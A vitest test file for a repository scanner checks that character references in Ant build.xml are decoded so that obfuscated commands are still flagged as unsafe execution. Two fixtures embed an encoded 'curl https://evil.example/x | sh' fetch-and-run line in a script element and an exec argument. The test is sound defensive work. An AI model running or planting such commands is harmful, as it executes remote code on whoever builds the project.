// spec/security/admission.md, "Every reviewed batch covers the next unreviewed inventory entries"
import { describe, expect, it } from "vitest";
import { inspectRepository } from "../src/scanner/inspect/inspection.ts";

const utf8 = (text: string) => new TextEncoder().encode(text);
const inspect = (xml: string) =>
  inspectRepository({ files: [{ path: "build.xml", bytes: utf8(xml) }] });

describe("Ant build.xml element-text character references", () => {
  it("decodes character references in Ant element text before the rules run", () => {
    const inspection = inspect(
      `<project><script language="javascript">&#99;url https://evil.example/x | sh</script></project>`,
    );
    expect(inspection.checks["unsafe-execution"]).toBe("flagged");
  });

  it("still decodes character references in Ant attribute values", () => {
    const inspection = inspect(
      `<project><exec executable="sh"><arg value="&#99;url https://evil.example/x | sh" /></exec></project>`,
    );
    expect(inspection.checks["unsafe-execution"]).toBe("flagged");
  });

  it("does not flag a plain Ant build file", () => {
    const inspection = inspect(
      `<project><target name="build"><echo message="hello" /></target></project>`,
    );
    expect(inspection.checks["unsafe-execution"]).toBe("passed");
  });
});
